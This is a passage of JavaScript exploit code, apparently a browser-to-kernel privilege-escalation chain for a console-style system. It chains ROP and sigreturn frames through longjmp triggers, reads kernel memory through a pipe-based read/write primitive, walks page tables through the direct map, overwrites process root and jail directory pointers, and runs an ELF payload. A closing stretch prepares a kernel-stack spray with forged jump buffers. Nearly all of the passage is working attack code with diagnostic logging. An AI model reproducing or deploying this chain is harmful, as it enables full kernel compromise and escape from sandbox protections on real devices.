p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000004000000040n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynReadTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x19000, 0x40); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-dynobj-130', `rd=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|addr=0x${p12DynReadTarget.toString(16)}|q0=0x${p12fdReadQ(0x19000).toString(16)}|q8=0x${p12fdReadQ(0x19008).toString(16)}|q10=0x${p12fdReadQ(0x19010).toString(16)}|q18=0x${p12fdReadQ(0x19018).toString(16)}|q20=0x${p12fdReadQ(0x19020).toString(16)}|q28=0x${p12fdReadQ(0x19028).toString(16)}|q30=0x${p12fdReadQ(0x19030).toString(16)}|q38=0x${p12fdReadQ(0x19038).toString(16)}`);
} else { probePost('p12esc2-dynobj-130', `addr=0x${p12DynReadTarget.toString(16)}|skip`); }
p12DynReadTarget = p12fdReadQ(0x18140);
if (p12FdOk(p12DynReadTarget)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000004000000040n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynReadTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x19000, 0x40); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-dynobj-140', `rd=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|addr=0x${p12DynReadTarget.toString(16)}|q0=0x${p12fdReadQ(0x19000).toString(16)}|q8=0x${p12fdReadQ(0x19008).toString(16)}|q10=0x${p12fdReadQ(0x19010).toString(16)}|q18=0x${p12fdReadQ(0x19018).toString(16)}|q20=0x${p12fdReadQ(0x19020).toString(16)}|q28=0x${p12fdReadQ(0x19028).toString(16)}|q30=0x${p12fdReadQ(0x19030).toString(16)}|q38=0x${p12fdReadQ(0x19038).toString(16)}`);
} else { probePost('p12esc2-dynobj-140', `addr=0x${p12DynReadTarget.toString(16)}|skip`); }
// PTE walk for libkernel_web base VA -> physical page via dmap, then read s0 first 0x1000 bytes through kernel R/W
p12WalkVa = p12LkBase;
p12WalkIdx4 = Number((p12WalkVa >> 39n) & 0x1ffn); p12WalkIdx3 = Number((p12WalkVa >> 30n) & 0x1ffn); p12WalkIdx2 = Number((p12WalkVa >> 21n) & 0x1ffn); p12WalkIdx1 = Number((p12WalkVa >> 12n) & 0x1ffn);
p12DynReadTarget = p12PmPml4 + BigInt(p12WalkIdx4 * 8);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynReadTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x19000, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12WalkE4 = p12fdReadQ(0x19000); p12WalkPa3 = p12WalkE4 & P12_PTE_ADDR_MASK;
p12DynReadTarget = p12DmapBase + p12WalkPa3 + BigInt(p12WalkIdx3 * 8);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynReadTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x19000, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12WalkE3 = p12fdReadQ(0x19000); p12WalkPa2 = p12WalkE3 & P12_PTE_ADDR_MASK;
p12DynReadTarget = p12DmapBase + p12WalkPa2 + BigInt(p12WalkIdx2 * 8);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynReadTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x19000, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12WalkE2 = p12fdReadQ(0x19000); p12WalkPs2m = (p12WalkE2 & 0x80n) !== 0n ? 1 : 0; p12WalkPa1 = p12WalkPs2m ? (p12WalkE2 & P12_PTE_2M_MASK) : (p12WalkE2 & P12_PTE_ADDR_MASK);
p12DynReadTarget = p12DmapBase + p12WalkPa1 + BigInt(p12WalkIdx1 * 8);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynReadTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x19000, 8); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12WalkE1 = p12fdReadQ(0x19000);
p12WalkPhys = p12WalkPs2m ? ((p12WalkE2 & P12_PTE_2M_MASK) | (p12WalkVa & 0x1fffffn)) : ((p12WalkE1 & P12_PTE_ADDR_MASK) | (p12WalkVa & 0xfffn));
p12WalkPage = p12WalkPhys & ~0xfffn;
probePost('p12esc2-walk-va', `va=0x${p12WalkVa.toString(16)}|i4=${p12WalkIdx4}|i3=${p12WalkIdx3}|i2=${p12WalkIdx2}|i1=${p12WalkIdx1}|e4=0x${p12WalkE4.toString(16)}|e3=0x${p12WalkE3.toString(16)}|e2=0x${p12WalkE2.toString(16)}|ps2m=${p12WalkPs2m}|e1=0x${p12WalkE1.toString(16)}|phys=0x${p12WalkPhys.toString(16)}|page=0x${p12WalkPage.toString(16)}|k1=${k1Count}`);
p12DynReadTarget = p12DmapBase + p12WalkPa1;
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynReadTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x1A000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12WalkTargetVa = p12GetpidAddr;
p12WalkTIdx = Number((p12WalkTargetVa >> 12n) & 0x1ffn);
p12WalkTE = p12fdReadQ(0x1A000 + p12WalkTIdx * 8);
p12WalkTPhys = p12WalkPs2m ? ((p12WalkE2 & P12_PTE_2M_MASK) | (p12WalkTargetVa & 0x1fffffn)) : ((p12WalkTE & P12_PTE_ADDR_MASK) | (p12WalkTargetVa & 0xfffn));
p12WalkTPage = p12WalkTPhys & ~0xfffn;
probePost('p12esc2-walk-ptpage', `pa1=0x${p12WalkPa1.toString(16)}|rd=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|va=0x${p12WalkTargetVa.toString(16)}|idx=${p12WalkTIdx}|pte=0x${p12WalkTE.toString(16)}|phys=0x${p12WalkTPhys.toString(16)}|page=0x${p12WalkTPage.toString(16)}|k1=${k1Count}`);
p12DynReadTarget = p12DmapBase + p12WalkTPage;
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000100000001000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12DynReadTarget);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + 0x1B000, 0x1000); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-walk-page', `rd=0x${hex32(stage_view.getUint32(RESULT_OFF, true))}|q0=0x${p12fdReadQ(0x1B000).toString(16)}|q8=0x${p12fdReadQ(0x1B008).toString(16)}|q10=0x${p12fdReadQ(0x1B010).toString(16)}|q18=0x${p12fdReadQ(0x1B018).toString(16)}|q20=0x${p12fdReadQ(0x1B020).toString(16)}|q28=0x${p12fdReadQ(0x1B028).toString(16)}|q30=0x${p12fdReadQ(0x1B030).toString(16)}|q38=0x${p12fdReadQ(0x1B038).toString(16)}`);
p12GetpidOff = Number(p12GetpidAddr & 0xfffn);
probePost('p12esc2-getpid-code', `off=0x${p12GetpidOff.toString(16)}|q0=0x${p12fdReadQ(0x1B000 + p12GetpidOff).toString(16)}|q8=0x${p12fdReadQ(0x1B000 + p12GetpidOff + 8).toString(16)}|q10=0x${p12fdReadQ(0x1B000 + p12GetpidOff + 0x10).toString(16)}|q18=0x${p12fdReadQ(0x1B000 + p12GetpidOff + 0x18).toString(16)}`);
p12DynOut = '';
for (p12SegI = 0; p12SegI < 0x1000; p12SegI += 8) { p12WalkVal = p12fdReadQ(0x1B000 + p12SegI); if (p12WalkVal === 4n || p12WalkVal === 5n || p12WalkVal === 6n || p12WalkVal === 7n || p12WalkVal === 10n || p12WalkVal === 11n || p12WalkVal === 0x6ffffef5n || (p12WalkVal >= 0x800000000n && p12WalkVal < 0x900000000n)) { if (p12DynOut.length < 1700) p12DynOut += '|' + p12SegI.toString(16) + '=' + p12WalkVal.toString(16); } }
probePost('p12esc2-walk-tags', p12DynOut.slice(0, 1800));
}
stage_write64(stage_view, p12rtOut + 0x00, p12ourCdir); stage_write64(stage_view, p12rtOut + 0x08, p12ourRdir); stage_write64(stage_view, p12rtOut + 0x10, p12ourJdir);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000000000000n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12ourFd + 8n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(4, p12fdHitFd, stage.backing + p12rtOut, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdRestoreRootWr = stage_view.getUint32(RESULT_OFF, true);
probePost('p12sh-fds-restore', `restoreWr=0x${hex32(p12fdRestoreRootWr)}|k1=${k1Count}`);
stage_view.setUint32(0x1A010, 0x00c3c031, true);
for (p12DumpI = 0x1A014; p12DumpI < 0x1A020; p12DumpI++) stage_raw[p12DumpI] = 0;
p12_frame(4, p12JxNewWfd, stage.backing + 0x1A010, 0x10); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12JxNewRfd, p12JxRwNum + 0x100, 0x10); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
probePost('p12esc2-smoke-stub', `stub=0x${(p12JxRxNum + 0x100).toString(16)}|k1=${k1Count}`);
if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; }
probePost('p12esc2-smoke-pre', `stub=0x${(p12JxRxNum + 0x100).toString(16)}|k1=${k1Count}`);
triggerK1(stage.backing + 0x1D400, p12JxRxNum + 0x100);
probePost('p12esc2-smoke-ret', `k1=${k1Count}`);
if (p12ElfEntryNum && p12OvrOk && p12SdkTestOk && p12RunPayload) {
 stage_view.setUint32(0x1D500, p12LdPipeRfd, true); stage_view.setUint32(0x1D504, p12LdPipeWfd, true);
 stage_view.setUint32(0x1D510, p12LdMaster, true); stage_view.setUint32(0x1D514, p12LdVictim, true);
 stage_view.setUint32(0x1D520, 0, true);
 stage_write64(stage_view, 0x1D400 + 0x00, p12GetpidAddr);
 stage_write64(stage_view, 0x1D400 + 0x08, BigInt(stage.backing + 0x1D500));
 stage_write64(stage_view, 0x1D400 + 0x10, BigInt(stage.backing + 0x1D510));
 stage_write64(stage_view, 0x1D400 + 0x18, p12KpPipeObj);
 stage_write64(stage_view, 0x1D400 + 0x20, p12KdataBase);
 stage_write64(stage_view, 0x1D400 + 0x28, BigInt(stage.backing + 0x1D520));
 probePost('p12esc2-elx-pre', `entry=0x${p12ElfEntryNum.toString(16)}|args=0x${(stage.backing + 0x1D400).toString(16)}|getpid=0x${p12GetpidAddr.toString(16)}|kpipe=0x${p12KpPipeObj.toString(16)}|kdata=0x${p12KdataBase.toString(16)}|ovr=${p12OvrOk}|rwpipe=${p12LdPipeRfd},${p12LdPipeWfd}|rwpair=${p12LdMaster},${p12LdVictim}|k1=${k1Count}`);
 triggerK1(stage.backing + 0x1D400, p12ElfEntryNum);
 p12PayloadOut = stage_view.getInt32(0x1D520, true);
 probePost('p12esc2-elx-ret', `out=${p12PayloadOut}|entry=0x${p12ElfEntryNum.toString(16)}|k1=${k1Count}`);
} else {
 probePost('p12esc2-elx-skip', `entry=0x${p12ElfEntryNum.toString(16)}|ovr=${p12OvrOk}|sdk=${p12SdkTestOk}|k1=${k1Count}`);
}
function p12DynScan(base, size) {
  if (base <= 0x10000n || size <= 0n) return '|empty';
  const cap = size > 0x40000n ? 0x40000n : size;
  let out = '';
  for (let off = 0n; off < cap; off += 0x4000n) {
    const want = cap - off < 0x4000n ? cap - off : 0x4000n;
    const n = Number(want);
    let data;
    try { data = read_memory(base + off, n, 'DYNSCAN'); } catch (e) { return out + '|err:0x' + off.toString(16) + ':' + String(e).slice(0, 30); }
    for (let i = 0; i + 16 <= n; i += 8) {
      if (read_qword(data, i) !== 5n) continue;
      let sym = 0n, strsz = 0n, syment = 0n, hash = 0n, gnu = 0n, rela = 0n, relasz = 0n, jmprel = 0n, pltgot = 0n, found6 = 0;
      for (let k = -2; k <= 4; k++) {
        const j = i + k * 16;
        if (j < 0 || j + 16 > n) continue;
        const t = read_qword(data, j);
        const v = read_qword(data, j + 8);
        if (t === 6n) { sym = v; found6 = 1; }
        else if (t === 10n) strsz = v;
        else if (t === 11n) syment = v;
        else if (t === 4n) hash = v;
        else if (t === 0x6ffffef5n) gnu = v;
        else if (t === 7n) rela = v;
        else if (t === 8n) relasz = v;
        else if (t === 23n) jmprel = v;
        else if (t === 3n) pltgot = v;
      }
      if (found6) {
        const strtab = read_qword(data, i + 8);
        return `|dyn=0x${(base + off + BigInt(i - 16)).toString(16)}|strtab=0x${strtab.toString(16)}|sym=0x${sym.toString(16)}|strsz=0x${strsz.toString(16)}|syment=0x${syment.toString(16)}|hash=0x${hash.toString(16)}|gnu=0x${gnu.toString(16)}|rela=0x${rela.toString(16)}|relasz=0x${relasz.toString(16)}|jmprel=0x${jmprel.toString(16)}|pltgot=0x${pltgot.toString(16)}`;
      }
    }
  }
  return out + '|none';
}
const p12FsSummary = `dev=${hex32(p12FsDevFd)}|root=${hex32(p12FsRootFd)}|sys=${hex32(p12FsSystemFd)}|user=${hex32(p12FsUserFd)}|data=${hex32(p12FsDataFd)}|app0=${hex32(p12FsApp0Fd)}|tmp=${hex32(p12FsTmpFd)}|save=${hex32(p12FsSaveFd)}|av=${hex32(p12FsAvFd)}|devrd=${hex32(p12FsDevRd)}|userrd=${hex32(p12FsUserRd)}|avrd=${hex32(p12FsAvRd)}|usys=${hex32(p12FsUsysFd)}|usysrd=${hex32(p12FsUsysRd)}|uhome=${hex32(p12FsUhomeFd)}|uhomerd=${hex32(p12FsUhomeRd)}|uhid=${hex32(p12FsUhidFd)}|uhidrd=${hex32(p12FsUhidRd)}|wk=${hex32(p12FsWkFd)}|wkrd=${hex32(p12FsWkRd)}`;
verdict(`P12FD_GPU_WRITE|payloadWr=0x${hex32(p12GpPayloadWr)}|leafWr=0x${hex32(p12GpLeafWr)}|io=0x${hex32(p12GpSub)}|ns=0x${hex32(p12GpWait)}|drain=0x${hex32(p12GpDrainRd)}|restoreWr=0x${hex32(p12GpRestoreWr)}|restoreVal=0x${p12GpRestoreVal.toString(16)}|expect=0x${p12GpuLeaf.toString(16)}|jx=0x${p12JxMem.toString(16)}|jxOk=${p12JxMem === 0x1122334455667788n ? 1 : 0}|modRv=0x${hex32(p12JxRv659)}|modN=${p12JxModN}|fs=${p12FsSummary}`, (p12GpPayloadWr === 0x400 && p12GpLeafWr === 8 && p12GpRestoreWr === 8 && p12GpRestoreVal === p12GpuLeaf && p12JxMem === 0x1122334455667788n && p12JxRv659 === 0 && p12JxModN > 0) ? 'pass' : 'fail');
return;

    // Preallocate the user-stack region before freeing victim P.
    // Child threads cannot safely call a libkernel wrapper with TLS=0. Instead
    // start them in longjmp -> child SROP -> raw select(0,NULL,NULL,NULL,NULL),
    // which blocks in the kernel without TLS or wrapper argument assumptions.
    const KSTK_N = 144;
    const KSTK_STACK = 0x8000;
    const KSTK_STACK_TOTAL = KSTK_N * KSTK_STACK;
    const KSTK_PARAM_OFF = 0x12000;
    const CHILD_UC = 0x13000;
    const CHILD_JMP1 = 0x13500;
    const CHILD_JMP2 = 0x13600;
    const CHILD_OUTER = 0x13700;
    const CHILD_INNER = 0x13800;
    const CHILD_RSP_OFF = 0x13a00;
    const CHILD_PIPE_FDS_OFF = 0x13b00;
    const CHILD_BUF_OFF = 0x13c00;
    // Create a blocking pipe. Child thread does raw read(read_fd, buf, 1) with
    // the write end kept open in the parent, so the syscall sleeps forever.
    p12_frame(687, stage.backing + CHILD_PIPE_FDS_OFF, 0, 0, 0, 0, 0);
    seed_result(RESULT_OFF);
    seed_result(SIGFAIL_OFF);
    setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
    probePreWait('kstk-pipe');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const kpipeL = stage_view.getUint32(RESULT_OFF, true);
    const kpipeH = stage_view.getUint32(RESULT_OFF + 4, true);
    probePost('kstk-pipe', `res=0x${hex32(kpipeH)}${hex32(kpipeL)}`);
    if (kpipeL !== 0 || kpipeH !== 0) { verdict('KSTK_PIPE_FAIL|res=0x' + hex32(kpipeH) + hex32(kpipeL), 'fail'); return; }
    const kstkReadFd = stage_view.getUint32(CHILD_PIPE_FDS_OFF, true);
    probePost('kstk-pipe-fds', `read=0x${hex32(kstkReadFd)}|write=0x${hex32(stage_view.getUint32(CHILD_PIPE_FDS_OFF + 4, true))}`);

    for (let i = 0; i < uc_backup.length; i++) stage_raw[CHILD_UC + i] = uc_backup[i];
    stage_write64(stage_view, CHILD_UC + 0x48, kstkReadFd); // RDI read_fd
    stage_write64(stage_view, CHILD_UC + 0x50, stage.backing + CHILD_BUF_OFF); // RSI buf
    stage_write64(stage_view, CHILD_UC + 0x58, 1); // RDX count=1
    stage_write64(stage_view, CHILD_UC + 0x60, 0); // RCX
    stage_write64(stage_view, CHILD_UC + 0x68, 0); // R8
    stage_write64(stage_view, CHILD_UC + 0x70, 0); // R9
    stage_write64(stage_view, CHILD_UC + 0x78, 3); // RAX = read
    stage_write64(stage_view, CHILD_UC + 0x88, 0); // RBP
    stage_write64(stage_view, CHILD_UC + 0x90, 0); // R10
    stage_write64(stage_view, CHILD_UC + 0xE0, trampoline); // RIP -> syscall
    stage_write64(stage_view, CHILD_UC + 0xF8, stage.backing + CHILD_RSP_OFF); // RSP
    stage_write64(stage_view, CHILD_UC + 0x110, 0x10000); // fpformat NODEV
    for (let i = 0; i < 16; i++) stage_write64(stage_view, CHILD_RSP_OFF + i * 8, targets.ret);
    stage_write64(stage_view, CHILD_OUTER + 0x00, targets.pop_rdi);
    stage_write64(stage_view, CHILD_OUTER + 0x08, stage.backing + CHILD_JMP2);
    stage_write64(stage_view, CHILD_OUTER + 0x10, targets.pop_rsi);
    stage_write64(stage_view, CHILD_OUTER + 0x18, SIGRET_NO);
    for (let i = 0; i < 16; i++) stage_write64(stage_view, CHILD_OUTER + 0x20 + i * 8, targets.ret);
    stage_write64(stage_view, CHILD_OUTER + 0xA0, targets.longjmp_fn);
    forgeJmpbufAt(CHILD_JMP1, targets.pop_rdi, stage.backing + CHILD_OUTER);
    stage_write64(stage_view, CHILD_INNER + 0x00, targets.pop_rdi);
    stage_write64(stage_view, CHILD_INNER + 0x08, stage.backing + CHILD_UC);
    stage_write64(stage_view, CHILD_INNER + 0x10, trampoline);
    for (let i = 0; i < 17; i++) stage_write64(stage_view, CHILD_INNER + 0x18 + i * 8, targets.ret);
    forgeJmpbufAt(CHILD_JMP2, targets.pop_rdi, stage.backing + CHILD_INNER);
